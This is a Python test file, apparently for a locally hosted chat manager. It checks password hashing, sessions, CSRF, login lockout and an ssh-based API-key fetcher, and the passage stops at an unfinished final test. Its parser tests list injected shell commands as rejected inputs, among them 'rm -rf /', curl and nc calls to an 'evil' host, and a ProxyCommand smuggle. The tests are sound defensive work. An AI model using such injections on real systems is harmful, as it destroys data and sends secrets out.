"""Phase 4 tests: password login, sessions, CSRF, lockout, and the note-command API-key provider.
Temp directories and mock gateways only; the live database, the real password file and STRATA are never touched.
The key provider is exercised with a FAKE runner, so no test spawns ssh."""
import contextlib
import io
import json
import logging
import os
import subprocess
import sys
import tempfile
import time
import types
import unittest
from pathlib import Path
from unittest import mock

sys.dont_write_bytecode = True
HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))
sys.path.insert(0, str(HERE))

import auth as authmod  # noqa: E402
import db as dbmod  # noqa: E402
import server  # noqa: E402
import upstream  # noqa: E402
from test_phase3_server import KEY, TEST_PW, Harness, make_auth  # noqa: E402

APP = HERE.parent / "app.py"
NOTE_TEXT = "ssh kaggle3 cat /kaggle/temp/strata-home/state/api_key\r\n!cat /kaggle/temp/strata-home/state/api_key"
GOOD_ARGV = ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=25", "kaggle3", "cat", "/kaggle/temp/strata-home/state/api_key"]


class Clock:
    def __init__(self):
        self.t = 1000.0

    def __call__(self):
        return self.t


class FakeRunner:
    """Stands in for subprocess.run. Each result is ('ok', key) | ('text', stdout) | ('fail', stderr) | ('raise', exc); the last one repeats."""

    def __init__(self, *results):
        self.results = list(results)
        self.calls = []

    def __call__(self, argv, **kw):
        self.calls.append((list(argv), kw))
        kind, val = self.results.pop(0) if len(self.results) > 1 else self.results[0]
        if kind == "raise":
            raise val
        if kind == "ok":
            return types.SimpleNamespace(stdout=val + "\n", stderr="", returncode=0)
        if kind == "text":
            return types.SimpleNamespace(stdout=val, stderr="", returncode=0)
        return types.SimpleNamespace(stdout="", stderr=val, returncode=255)


def make_note(directory, text=NOTE_TEXT):
    p = Path(directory) / "note.txt"
    p.write_text(text, encoding="utf-8", newline="")
    return p


def store_in(directory, **kw):
    return authmod.PasswordStore(Path(directory) / authmod.AUTH_FILE, kdf_n=kw.pop("kdf_n", 2 ** 10))


# ============================================================ password store
class TestPasswordStore(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.dir = Path(self.td.name)

    def tearDown(self):
        self.td.cleanup()

    def test_default_hash_parameters_and_no_plaintext_on_disk(self):
        st = authmod.PasswordStore(self.dir / authmod.AUTH_FILE)        # default (production) cost
        res = st.set_password(TEST_PW)
        raw = (self.dir / authmod.AUTH_FILE).read_text(encoding="utf-8")
        d = json.loads(raw)
        self.assertEqual((d["kdf"], d["n"], d["r"], d["p"]), ("scrypt", 2 ** 15, 8, 1))
        import base64
        self.assertEqual(len(base64.b64decode(d["salt"])), 16)
        self.assertEqual(len(base64.b64decode(d["hash"])), 32)
        self.assertNotIn(TEST_PW, raw)
        self.assertEqual(d["generation"], 1)
        self.assertEqual(res["generation"], 1)
        self.assertTrue(st.verify(TEST_PW))

    def test_verify_right_wrong_and_garbage(self):
        st = store_in(self.dir)
        st.set_password(TEST_PW)
        self.assertTrue(st.verify(TEST_PW))
        for bad in ("", "wrong password here", TEST_PW + "x", TEST_PW.upper(), None, 12345, b"bytes", "x" * 257):
            self.assertFalse(st.verify(bad), repr(bad)[:30])

    def test_length_rules(self):
        st = store_in(self.dir)
        with self.assertRaises(authmod.AuthConfigError):
            st.set_password("a" * (authmod.MIN_PASSWORD_LEN - 1))
        with self.assertRaises(authmod.AuthConfigError):
            st.set_password("a" * (authmod.MAX_PASSWORD_LEN + 1))
        self.assertFalse((self.dir / authmod.AUTH_FILE).exists())
        st.set_password("a" * authmod.MIN_PASSWORD_LEN)
        self.assertTrue(st.is_configured())

    def test_change_needs_the_current_password_and_failure_changes_nothing(self):
        st = store_in(self.dir)
        st.set_password(TEST_PW)
        before = (self.dir / authmod.AUTH_FILE).read_bytes()
        for cur in (None, "", "not the password"):
            with self.assertRaises(authmod.AuthConfigError):
                st.set_password("another long password!", cur)
        self.assertEqual((self.dir / authmod.AUTH_FILE).read_bytes(), before)
        res = st.set_password("another long password!", TEST_PW)
        self.assertEqual(res["generation"], 2)
        self.assertTrue(st.verify("another long password!"))
        self.assertFalse(st.verify(TEST_PW))

    def test_same_password_twice_gets_a_new_salt_and_hash(self):
        st = store_in(self.dir)
        st.set_password(TEST_PW)
        a = json.loads((self.dir / authmod.AUTH_FILE).read_text())
        st.set_password(TEST_PW, TEST_PW)
        b = json.loads((self.dir / authmod.AUTH_FILE).read_text())
        self.assertNotEqual(a["salt"], b["salt"])
        self.assertNotEqual(a["hash"], b["hash"])

    def test_unicode_is_normalized_so_the_same_keystrokes_match(self):
        st = store_in(self.dir)
        st.set_password("pa\u0308ssword-\uff11\uff12\uff13\uff14\uff15")          # a + combining diaeresis, full-width digits
        self.assertTrue(st.verify("p\u00e4ssword-12345"))                          # precomposed ä, ASCII digits

    def test_damaged_file_fails_closed(self):
        p = self.dir / authmod.AUTH_FILE
        for junk in ("not json", "{}", '{"kdf": "scrypt"}', '{"kdf":"md5","n":1,"r":1,"p":1,"generation":1,"salt":"AA==","hash":"AA=="}',
                     '{"kdf":"scrypt","n":1024,"r":8,"p":1,"generation":1,"salt":"!!","hash":"!!"}'):
            p.write_text(junk, encoding="utf-8")
            st = store_in(self.dir)
            with self.assertRaises(authmod.AuthConfigError, msg=junk):
                st.is_configured()
            am = authmod.AuthManager(st, fail_delay_s=0)
            self.assertFalse(am.configured())
            with self.assertRaises(authmod.AuthError) as cx:
                am.login(TEST_PW)
            self.assertEqual(cx.exception.status, 503)

    def test_missing_file_means_not_configured_and_login_is_refused(self):
        st = store_in(self.dir)
        self.assertFalse(st.is_configured())
        self.assertEqual(st.generation(), 0)
        with self.assertRaises(authmod.AuthConfigError):
            st.verify(TEST_PW)
        with self.assertRaises(authmod.AuthError) as cx:
            authmod.AuthManager(st, fail_delay_s=0).login(TEST_PW)
        self.assertEqual((cx.exception.status, cx.exception.code), (503, "not_configured"))
        self.assertIn("set-password", str(cx.exception))

    def test_write_is_atomic_and_leaves_no_temp_file(self):
        st = store_in(self.dir)
        st.set_password(TEST_PW)
        self.assertEqual(sorted(p.name for p in self.dir.iterdir()), [authmod.AUTH_FILE])

    @unittest.skipUnless(os.name == "nt", "ACL check is Windows-specific")
    def test_file_is_restricted_to_the_current_windows_user(self):
        st = store_in(self.dir)
        res = st.set_password(TEST_PW)
        self.assertTrue(res["acl_restricted"])
        out = subprocess.run(["icacls", str(self.dir / authmod.AUTH_FILE)], capture_output=True, text=True).stdout
        for broad in ("Everyone", "BUILTIN\\Users", "Authenticated Users"):
            self.assertNotIn(broad, out)
        self.assertIn(os.environ["USERNAME"].lower(), out.lower())

    def test_info_never_contains_hash_or_salt(self):
        st = store_in(self.dir)
        self.assertEqual(st.info(), {"configured": False})
        st.set_password(TEST_PW)
        d = json.loads((self.dir / authmod.AUTH_FILE).read_text())
        blob = json.dumps(st.info())
        self.assertNotIn(d["hash"], blob)
        self.assertNotIn(d["salt"], blob)


# ============================================================ sessions
class TestSessions(unittest.TestCase):
    def test_token_strength_and_storage(self):
        sm = authmod.SessionManager()
        toks = {sm.create(1)[0] for _ in range(10)}
        self.assertEqual(len(toks), 10)
        for t in toks:
            self.assertGreaterEqual(len(t), 43)                     # 256 bits, urlsafe base64
        token, sess = sm.create(1)
        self.assertNotIn(token, sm._s)                               # only a hash of the token is the key
        self.assertNotEqual(token, sess.csrf)
        self.assertIs(sm.get(token, 1), sess)

    def test_garbage_tokens_are_rejected(self):
        sm = authmod.SessionManager()
        sm.create(1)
        for bad in (None, "", "x", "x" * 500, "A" * 43, "../..", "a b"):
            self.assertIsNone(sm.get(bad, 1))

    def test_idle_timeout_and_activity_extends_it(self):
        clock = Clock()
        sm = authmod.SessionManager(idle_s=100, absolute_s=10_000, clock=clock)
        t, _ = sm.create(1)
        clock.t += 90
        self.assertIsNotNone(sm.get(t, 1))                           # activity at +90 resets the idle timer
        clock.t += 90
        self.assertIsNotNone(sm.get(t, 1))
        clock.t += 101
        self.assertIsNone(sm.get(t, 1))
        self.assertIsNone(sm.get(t, 1))                              # and it is gone for good

    def test_absolute_timeout_even_with_constant_activity(self):
        clock = Clock()
        sm = authmod.SessionManager(idle_s=100, absolute_s=300, clock=clock)
        t, _ = sm.create(1)
        for _ in range(5):
            clock.t += 50
            self.assertIsNotNone(sm.get(t, 1))
        clock.t += 51
        self.assertIsNone(sm.get(t, 1))

    def test_password_generation_change_invalidates(self):
        sm = authmod.SessionManager()
        t, _ = sm.create(1)
        self.assertIsNone(sm.get(t, 2))
        self.assertIsNone(sm.get(t, 1))

    def test_destroy(self):
        sm = authmod.SessionManager()
        t, _ = sm.create(1)
        sm.destroy(t)
        sm.destroy(t)
        sm.destroy(None)
        self.assertIsNone(sm.get(t, 1))
        self.assertEqual(sm.count(), 0)

    def test_session_cap_evicts_the_least_recently_used(self):
        clock = Clock()
        sm = authmod.SessionManager(max_sessions=3, clock=clock)
        toks = []
        for _ in range(3):
            clock.t += 1
            toks.append(sm.create(1)[0])
        clock.t += 1
        self.assertIsNotNone(sm.get(toks[0], 1))                     # touch the oldest: now toks[1] is the least recent
        clock.t += 1
        new, _ = sm.create(1)
        self.assertEqual(sm.count(), 3)
        self.assertIsNone(sm.get(toks[1], 1))
        for t in (toks[0], toks[2], new):
            self.assertIsNotNone(sm.get(t, 1))


# ============================================================ throttle + AuthManager
class TestThrottleAndLogin(unittest.TestCase):
    def test_throttle_schedule(self):
        clock = Clock()
        th = authmod.LoginThrottle(free=5, base_s=30, cap_s=900, clock=clock)
        for _ in range(4):
            th.failure()
            self.assertEqual(th.remaining(), 0)
        th.failure()                                                 # 5th -> 30 s
        self.assertEqual(th.remaining(), 31 - 1 + 0 if False else th.remaining())
        self.assertTrue(29 <= th.remaining() <= 31)
        clock.t += 31
        self.assertEqual(th.remaining(), 0)
        th.failure()                                                 # 6th -> 60 s
        self.assertTrue(59 <= th.remaining() <= 61)
        for _ in range(20):
            clock.t += 10_000
            th.failure()
        self.assertLessEqual(th.remaining(), 901)                    # capped
        th.success()
        self.assertEqual(th.remaining(), 0)

    def test_success_resets_the_failure_count(self):
        clock = Clock()
        am = authmod.AuthManager(self._store(), throttle=authmod.LoginThrottle(clock=clock), sessions=authmod.SessionManager(clock=clock), fail_delay_s=0)
        for _ in range(4):
            with self.assertRaises(authmod.AuthError):
                am.login("wrong wrong wrong")
        am.login(TEST_PW)
        for _ in range(4):                                           # four more wrong ones are still not a lock
            with self.assertRaises(authmod.AuthError) as cx:
                am.login("wrong wrong wrong")
            self.assertEqual(cx.exception.status, 401)

    def _store(self):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        st = store_in(td.name)
        st.set_password(TEST_PW)
        return st

    def test_lock_after_five_failures_refuses_even_the_right_password_then_recovers(self):
        clock = Clock()
        am = authmod.AuthManager(self._store(), throttle=authmod.LoginThrottle(clock=clock), sessions=authmod.SessionManager(clock=clock), fail_delay_s=0)
        for _ in range(5):
            with self.assertRaises(authmod.AuthError) as cx:
                am.login("wrong wrong wrong")
            self.assertEqual((cx.exception.status, cx.exception.code), (401, "bad_credentials"))
        with self.assertRaises(authmod.AuthError) as cx:
            am.login(TEST_PW)
        self.assertEqual((cx.exception.status, cx.exception.code), (429, "locked"))
        self.assertTrue(cx.exception.retry_after and 1 <= cx.exception.retry_after <= 31)
        clock.t += 32
        token, sess = am.login(TEST_PW)
        self.assertIsNotNone(am.authenticate(token))

    def test_failed_login_is_delayed(self):
        am = authmod.AuthManager(self._store(), fail_delay_s=0.25)
        t0 = time.monotonic()
        with self.assertRaises(authmod.AuthError):
            am.login("wrong wrong wrong")
        self.assertGreaterEqual(time.monotonic() - t0, 0.24)

    def test_sessions_do_not_survive_a_new_manager(self):
        st = self._store()
        am1 = authmod.AuthManager(st, fail_delay_s=0)
        token, _ = am1.login(TEST_PW)
        self.assertIsNotNone(am1.authenticate(token))
        am2 = authmod.AuthManager(st, fail_delay_s=0)                # a server restart
        self.assertIsNone(am2.authenticate(token))

    def test_logout(self):
        am = authmod.AuthManager(self._store(), fail_delay_s=0)
        token, _ = am.login(TEST_PW)
        am.logout(token)
        self.assertIsNone(am.authenticate(token))

    def test_nothing_secret_is_logged(self):
        stream = io.StringIO()
        h = logging.StreamHandler(stream)
        lg = logging.getLogger("chat_manager")
        lg.addHandler(h)
        lg.setLevel(logging.DEBUG)
        try:
            am = authmod.AuthManager(self._store(), fail_delay_s=0)
            with self.assertRaises(authmod.AuthError):
                am.login("a wrong password 123")
            token, sess = am.login(TEST_PW)
        finally:
            lg.removeHandler(h)
        out = stream.getvalue()
        self.assertIn("login failed", out)
        self.assertIn("login succeeded", out)
        for secret in (TEST_PW, "a wrong password 123", token, sess.csrf):
            self.assertNotIn(secret, out)


# ============================================================ HTTP layer
class TestHttpAuth(unittest.TestCase):
    def setUp(self):
        self.h = Harness()
        self.log_stream = io.StringIO()
        self.log_handler = logging.StreamHandler(self.log_stream)
        logging.getLogger("chat_manager").addHandler(self.log_handler)
        logging.getLogger("chat_manager").setLevel(logging.DEBUG)

    def tearDown(self):
        logging.getLogger("chat_manager").removeHandler(self.log_handler)
        self.h.close()

    def anon(self, method, path, body=None, **kw):
        return self.h.req(method, path, body, anon=True, **kw)

    def test_every_api_endpoint_needs_a_session(self):
        cid = self.h.new_conv()
        endpoints = [("GET", "/api/status"), ("GET", "/api/conversations"), ("POST", "/api/conversations"), ("GET", f"/api/conversations/{cid}"),
                     ("PATCH", f"/api/conversations/{cid}"), ("GET", f"/api/conversations/{cid}/messages"), ("POST", f"/api/conversations/{cid}/messages"),
                     ("GET", "/api/search?q=x"), ("GET", "/api/turns/" + "0" * 32), ("POST", "/api/auth/logout"), ("GET", "/api/nope"),
                     ("DELETE", "/api/conversations"), ("PUT", "/api/conversations"), ("OPTIONS", "/api/conversations")]
        for method, path in endpoints:
            body = {"title": "x", "content": "x", "client_request_id": "req-00000001"} if method in ("POST", "PATCH", "PUT") else None
            s, j, hd, raw = self.anon(method, path, body)
            self.assertEqual(s, 401, f"{method} {path}")
            self.assertEqual(j["error"]["code"], "auth_required")
            self.assertNotIn("Set-Cookie", hd)

    def test_unauthenticated_responses_leak_nothing(self):
        cid = self.h.new_conv()
        self.h.send(cid, "my private question about zeppelins", "req-00000001")
        self.h.wait_done(cid)
        for path in ("/api/conversations", f"/api/conversations/{cid}/messages", "/api/search?q=zeppelins", "/api/status"):
            s, j, hd, raw = self.anon("GET", path)
            self.assertEqual(s, 401)
            self.assertNotIn(b"zeppelin", raw)
            self.assertNotIn(cid.encode(), raw)

    def test_the_login_page_itself_is_public_and_holds_no_data(self):
        for p in ("/", "/index.html", "/static/app.js", "/static/style.css"):
            s, _, hd, raw = self.anon("GET", p)
            self.assertEqual(s, 200, p)
        s, _, _, page = self.anon("GET", "/")
        self.assertIn(b'id="login-form"', page)
        self.assertIn(b'type="password"', page)

    def test_auth_status_is_public_and_minimal(self):
        s, j, _, _ = self.anon("GET", "/api/auth/status")
        self.assertEqual((s, j), (200, {"configured": True, "authenticated": False, "csrf": None}))
        s, j, _, _ = self.h.req("GET", "/api/auth/status")
        self.assertEqual((s, j["configured"], j["authenticated"], j["csrf"]), (200, True, True, self.h.csrf))

    def test_wrong_password(self):
        s, j, hd, raw = self.anon("POST", "/api/auth/login", {"password": "definitely the wrong one"})
        self.assertEqual((s, j["error"]["code"]), (401, "bad_credentials"))
        self.assertNotIn("Set-Cookie", hd)
        self.assertNotIn(b"definitely the wrong one", raw)

    def test_login_cookie_and_response(self):
        s, j, hd, raw = self.anon("POST", "/api/auth/login", {"password": TEST_PW})
        self.assertEqual(s, 200)
        sc = hd["Set-Cookie"]
        name, _, rest = sc.partition("=")
        token = rest.split(";", 1)[0]
        self.assertEqual(name, "strata_session")
        self.assertGreaterEqual(len(token), 43)
        attrs = [a.strip() for a in sc.split(";")[1:]]
        self.assertIn("HttpOnly", attrs)
        self.assertIn("SameSite=Strict", attrs)
        self.assertIn("Path=/", attrs)
        self.assertIn("Max-Age=86400", attrs)
        self.assertEqual(j["authenticated"], True)
        self.assertNotEqual(j["csrf"], token)
        self.assertNotIn(token.encode(), raw)                        # the session token never appears in a body
        self.assertNotIn(TEST_PW.encode(), raw)
        self.assertEqual(hd["Cache-Control"], "no-store")
        self.assertEqual(hd["X-Frame-Options"], "DENY")
        self.assertIn("default-src 'self'", hd["Content-Security-Policy"])

    def test_login_input_validation(self):
        for body in ({}, {"password": ""}, {"password": 123}, {"password": None}, {"password": ["a"]}, {"password": "x" * 257}):
            s, j, _, _ = self.anon("POST", "/api/auth/login", body)
            self.assertEqual(s, 400, body)
        self.assertEqual(self.anon("POST", "/api/auth/login", raw=b'{"password":"x"}', headers={"Content-Type": "text/plain"})[0], 415)
        self.assertEqual(self.anon("POST", "/api/auth/login", raw=b"{nope", headers={"Content-Type": "application/json"})[0], 400)
        self.assertEqual(self.anon("GET", "/api/auth/login")[0], 401)       # wrong method: not a login, and not a hint either

    def test_csrf_token_is_required_for_state_changes(self):
        cookie = {"Cookie": self.h.cookie}
        s, j, _, _ = self.h.req("POST", "/api/conversations", {}, anon=True, headers=cookie)
        self.assertEqual((s, j["error"]["code"]), (403, "csrf"))
        s, j, _, _ = self.h.req("POST", "/api/conversations", {}, anon=True, headers={**cookie, "X-CSRF-Token": "wrong"})
        self.assertEqual((s, j["error"]["code"]), (403, "csrf"))
        s, j, _, _ = self.h.req("POST", "/api/conversations", {}, anon=True, headers={**cookie, "X-CSRF-Token": self.h.csrf[:-1]})
        self.assertEqual(s, 403)
        s, j, _, _ = self.h.req("POST", "/api/conversations", {}, anon=True, headers={**cookie, "X-CSRF-Token": self.h.csrf})
        self.assertEqual(s, 201)
        cid = j["conversation"]["conversation_id"]
        self.assertEqual(self.h.req("GET", "/api/conversations", anon=True, headers=cookie)[0], 200)      # reads need no CSRF header
        self.assertEqual(self.h.req("PATCH", f"/api/conversations/{cid}", {"title": "T"}, anon=True, headers=cookie)[0], 403)
        self.assertEqual(self.h.req("POST", f"/api/conversations/{cid}/messages", {"content": "hi", "client_request_id": "req-00000001"}, anon=True, headers=cookie)[0], 403)
        self.assertEqual(self.h.req("POST", "/api/auth/logout", {}, anon=True, headers=cookie)[0], 403)
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 200)                                 # the session survived the refused logout
        self.assertEqual(self.h.db.get_messages(cid), [])                                                 # and nothing was written

    def test_logout_invalidates_the_session_and_clears_the_cookie(self):
        s, j, hd, _ = self.h.req("POST", "/api/auth/logout", {})
        self.assertEqual((s, j), (200, {"authenticated": False}))
        self.assertIn("Max-Age=0", hd["Set-Cookie"])
        self.assertIn("HttpOnly", hd["Set-Cookie"])
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 401)
        self.assertEqual(self.h.req("GET", "/api/auth/status")[1]["authenticated"], False)
        self.assertEqual(self.h.login()[0], 200)                                                          # and a new login works
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 200)

    def test_two_sessions_are_independent(self):
        first = (self.h.cookie, self.h.csrf)
        self.assertEqual(self.h.login()[0], 200)
        second = (self.h.cookie, self.h.csrf)
        self.assertNotEqual(first[0], second[0])
        self.h.req("POST", "/api/auth/logout", {})                                                       # logs out the second
        self.h.cookie, self.h.csrf = first
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 200)                                # the first still works
        self.h.cookie, self.h.csrf = second
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 401)

    def test_changing_the_password_logs_everybody_out(self):
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 200)
        self.h.auth.store.set_password("a brand new password 42", TEST_PW)
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 401)
        self.assertEqual(self.h.login(TEST_PW)[0], 401)                                                  # the old password no longer works
        self.assertEqual(self.h.login("a brand new password 42")[0], 200)
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 200)

    def test_forged_and_malformed_cookies(self):
        for ck in ("strata_session=abc", "strata_session=", "strata_session", "other=" + self.h.cookie.split("=", 1)[1],
                   "strata_session=" + "A" * 5000, "strata_session=\"quoted\"", ";;;", "strata_session=%00"):
            s, j, _, _ = self.h.req("GET", "/api/conversations", anon=True, headers={"Cookie": ck})
            self.assertEqual(s, 401, ck[:40])

    def test_a_valid_token_in_the_url_or_body_is_not_accepted(self):
        token = self.h.cookie.split("=", 1)[1]
        self.assertEqual(self.anon("GET", f"/api/conversations?strata_session={token}")[0], 401)
        self.assertEqual(self.anon("POST", "/api/conversations", {"strata_session": token, "csrf": self.h.csrf})[0], 401)
        self.assertEqual(self.h.req("GET", "/api/conversations", anon=True, headers={"X-Session": token, "Authorization": f"Bearer {token}"})[0], 401)

    def test_host_and_origin_checks_come_before_authentication(self):
        s, j, _, _ = self.h.req("GET", "/api/conversations", host="evil.example:80")
        self.assertEqual((s, j["error"]["code"]), (403, "forbidden_host"))
        s, j, _, _ = self.h.req("GET", "/api/conversations", headers={"Origin": "http://evil.example"})
        self.assertEqual((s, j["error"]["code"]), (403, "forbidden_origin"))
        s, j, _, _ = self.h.req("POST", "/api/auth/login", {"password": TEST_PW}, anon=True, headers={"Origin": "http://evil.example"})
        self.assertEqual(s, 403)                                                                         # no cross-site login either

    def test_lockout_over_http_blocks_login_only(self):
        for _ in range(5):
            self.assertEqual(self.h.login("wrong wrong wrong")[0], 401)
        s, j, hd = self.h.login(TEST_PW)
        self.assertEqual((s, j["error"]["code"]), (429, "locked"))
        self.assertTrue(hd["Retry-After"].isdigit())
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 200)                                # the logged-in session is not affected
        self.assertEqual(self.anon("GET", "/api/auth/status")[0], 200)

    def test_removing_the_password_file_fails_closed(self):
        os.remove(self.h.auth.store.path)
        s, j, _, _ = self.h.req("POST", "/api/auth/login", {"password": TEST_PW}, anon=True)
        self.assertEqual((s, j["error"]["code"]), (503, "not_configured"))
        self.assertEqual(self.h.req("GET", "/api/conversations")[0], 401)                                # even the old session is refused
        self.assertEqual(self.anon("GET", "/api/auth/status")[1]["configured"], False)

    def test_make_server_cannot_be_started_without_an_auth_manager(self):
        with self.assertRaises(TypeError):
            server.make_server(self.h.service, 0)
        for bad in (None, object(), "auth"):
            with self.assertRaises(TypeError):
                server.make_server(self.h.service, 0, auth=bad)

    def test_no_secret_in_logs_bodies_or_files(self):
        cid = self.h.new_conv()
        self.h.send(cid, "hello there", "req-00000001")
        self.h.wait_done(cid)
        self.anon("POST", "/api/auth/login", {"password": "an incorrect password"})
        token = self.h.cookie.split("=", 1)[1]
        bodies = []
        for method, path in (("GET", "/api/status"), ("GET", "/api/conversations"), ("GET", f"/api/conversations/{cid}/messages")):
            bodies.append(self.h.req(method, path)[3])
        st_body = self.h.req("GET", "/api/auth/status")[3]                  # by design this one returns the CSRF token to the logged-in page
        for sec in (TEST_PW, KEY, token):
            self.assertNotIn(sec.encode(), st_body)
        s, j, hd, raw = self.anon("POST", "/api/auth/login", {"password": TEST_PW})
        bodies.append(raw)
        self.h.req("POST", "/api/auth/logout", {})
        secrets_ = [TEST_PW, "an incorrect password", KEY, token, self.h.csrf]
        logs = self.log_stream.getvalue()
        for sec in secrets_:
            self.assertNotIn(sec, logs, "secret in log")
            for b in bodies:
                self.assertNotIn(sec.encode(), b, "secret in a response body")
        # nothing secret reached disk: scan every file the instance wrote (database, WAL, password file)
        self.h.db.checkpoint("PASSIVE")
        scanned = 0
        for p in Path(self.h.td.name).rglob("*"):
            if p.is_file():
                data = p.read_bytes()
                scanned += 1
                for sec in secrets_:
                    self.assertNotIn(sec.encode(), data, f"secret found in {p.name}")
        self.assertGreaterEqual(scanned, 2)


# ============================================================ server.main fail-closed startup
class TestStartupRefusals(unittest.TestCase):
    def _run_main(self, argv):
        err, out = io.StringIO(), io.StringIO()
        with contextlib.redirect_stderr(err), contextlib.redirect_stdout(out):
            rc = server.main(argv)
        return rc, err.getvalue(), out.getvalue()

    def test_refuses_to_start_without_a_password(self):
        with tempfile.TemporaryDirectory() as td:
            dbmod.ChatDB(Path(td) / "chat.db").close()
            rc, err, out = self._run_main(["--data-dir", td, "--port", "0", "--key-command-file", str(Path(td) / "none.txt")])
            self.assertEqual(rc, 1)
            self.assertIn("set-password", err)
            self.assertIn("will not start", err)
            self.assertNotIn("running at", out)

    def test_refuses_to_start_with_a_damaged_password_file(self):
        with tempfile.TemporaryDirectory() as td:
            dbmod.ChatDB(Path(td) / "chat.db").close()
            (Path(td) / authmod.AUTH_FILE).write_text("garbage", encoding="utf-8")
            rc, err, out = self._run_main(["--data-dir", td, "--port", "0"])
            self.assertEqual(rc, 1)
            self.assertIn("damaged", err)

    def test_refuses_to_start_without_a_database(self):
        with tempfile.TemporaryDirectory() as td:
            store_in(td).set_password(TEST_PW)
            rc, err, out = self._run_main(["--data-dir", td, "--port", "0"])
            self.assertEqual(rc, 1)
            self.assertIn("init", err)
            self.assertFalse((Path(td) / "chat.db").exists())                # and it did not create one


# ============================================================ the note-command key provider
class TestParseKeyCommand(unittest.TestCase):
    def test_the_real_note_shape_is_accepted(self):
        self.assertEqual(upstream.parse_key_command(NOTE_TEXT), ("kaggle3", "/kaggle/temp/strata-home/state/api_key"))
        self.assertEqual(upstream.parse_key_command("# my note\n\n  ssh   kaggle3   cat   /kaggle/temp/strata-home/state/api_key  \n"),
                         ("kaggle3", "/kaggle/temp/strata-home/state/api_key"))

    def test_anything_but_the_exact_command_is_rejected(self):
        bad = [
            "", "\n\n", "!cat /kaggle/temp/strata-home/state/api_key", "scp kaggle3 cat /x/api_key",
            "ssh kaggle3 cat /kaggle/x/api_key; rm -rf /", "ssh kaggle3 cat /kaggle/x/api_key && curl http://evil", "ssh kaggle3 cat /kaggle/x/api_key | nc evil 1",
            "ssh kaggle3 'cat /kaggle/x/api_key'", "ssh -o ProxyCommand=evil kaggle3 cat /kaggle/x/api_key", "ssh -oProxyCommand=evil cat /kaggle/x/api_key",
            "ssh -J jump kaggle3 cat /kaggle/x/api_key", "ssh kaggle3 cat /kaggle/x/other_file", "ssh kaggle3 cat /kaggle/../etc/api_key",
            "ssh kaggle3 cat relative/api_key", "ssh kaggle3 cat /kaggle/x/api_key$(id)", "ssh kaggle3 cat /kaggle/x/api key", "ssh kaggle3 rm /kaggle/x/api_key",
            "ssh kaggle3 cat /kaggle/x/api_key extra", "ssh kaggle3", "ssh", "ssh 'unbalanced cat /x/api_key", "ssh kaggle3 cat `id`/api_key",
            "ssh evil rm x\nssh kaggle3 cat /kaggle/x/api_key",           # only the FIRST ssh line counts, a later good line cannot rescue a bad one
        ]
        for text in bad:
            with self.assertRaises(ValueError, msg=text):
                upstream.parse_key_command(text)


class TestNoteKeyProvider(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.dir = Path(self.td.name)
        self.note = make_note(self.dir)
        self.clock = Clock()

    def tearDown(self):
        self.td.cleanup()

    def provider(self, *results, note=None):
        self.runner = FakeRunner(*results)
        return upstream.NoteKeyProvider(note or self.note, clock=self.clock, runner=self.runner)

    def test_runs_exactly_the_validated_command_without_a_shell(self):
        p = self.provider(("ok", "KEY-abcdefgh-0001"))
        self.assertEqual(p.get(), "KEY-abcdefgh-0001")
        argv, kw = self.runner.calls[0]
        self.assertEqual(argv, GOOD_ARGV)
        self.assertIsInstance(argv, list)
        self.assertFalse(kw.get("shell", False))
        self.assertTrue(kw["capture_output"])
        self.assertEqual(kw["stdin"], subprocess.DEVNULL)
        self.assertGreater(kw["timeout"], 0)
        p.get()
        self.assertEqual(len(self.runner.calls), 1)                  # cached in memory, no second ssh

    def test_key_is_kept_in_memory_only(self):
        before = sorted(p.name for p in self.dir.iterdir())
        p = self.provider(("ok", "KEY-abcdefgh-0001"))
        p.get()
        self.assertEqual(sorted(x.name for x in self.dir.iterdir()), before)
        self.assertNotIn("KEY-abcdefgh-0001", repr(p))
        self.assertNotIn("KEY-abcdefgh-0001", json.dumps(p.state()))
        self.assertEqual(p.state(), {"available": True, "error": None})

    def test_missing_or_unsafe_note_executes_nothing(self):
        for note in (self.dir / "missing.txt", make_note(self.dir, "ssh kaggle3 cat /kaggle/x/api_key; reboot"), make_note(self.dir, "!cat /x/api_key"),
                     make_note(self.dir, "")):
            p = self.provider(("ok", "KEY-abcdefgh-0001"), note=note)
            with self.assertRaises(upstream.UpstreamError) as cx:
                p.get()
            self.assertEqual(cx.exception.kind, "key")
            self.assertEqual(self.runner.calls, [])
            self.assertTrue(str(cx.exception).startswith("Inference is unavailable"))

    def test_the_note_is_reread_on_every_fetch(self):
        p = self.provider(("ok", "KEY-abcdefgh-0001"))
        p.get()
        make_note(self.dir, "ssh other-alias cat /srv/keys/api_key")
        p.get(refresh=True)
        self.assertEqual(self.runner.calls[1][0][-3:], ["other-alias", "cat", "/srv/keys/api_key"])

    def test_bad_outputs_are_rejected_and_never_echoed(self):
        cases = [("fail", "STDERR-SECRET-xyz Permission denied (publickey)"), ("text", "Permission denied, please try again.\n"),
                 ("text", "abc\n"), ("text", ""), ("text", "two words here ok\n"), ("text", "x" * 600), ("raise", OSError("ssh.exe STDERR-SECRET-xyz")),
                 ("raise", subprocess.TimeoutExpired("ssh", 40)), ("raise", subprocess.SubprocessError("STDERR-SECRET-xyz"))]
        for case in cases:
            p = self.provider(case)
            with self.assertRaises(upstream.UpstreamError) as cx:
                p.get()
            msg = str(cx.exception)
            self.assertEqual(cx.exception.kind, "key")
            for leak in ("STDERR-SECRET", "Permission denied", "two words"):
                self.assertNotIn(leak, msg, repr(case)[:50])
            self.assertFalse(p.state()["available"])
            self.assertEqual(p.state()["error"], msg)

    def test_output_whitespace_is_stripped(self):
        self.assertEqual(self.provider(("text", "  KEY-abcdefgh-0002\r\n\r\n")).get(), "KEY-abcdefgh-0002")

    def test_ensure_never_raises_and_retries_no_more_than_every_30_seconds(self):
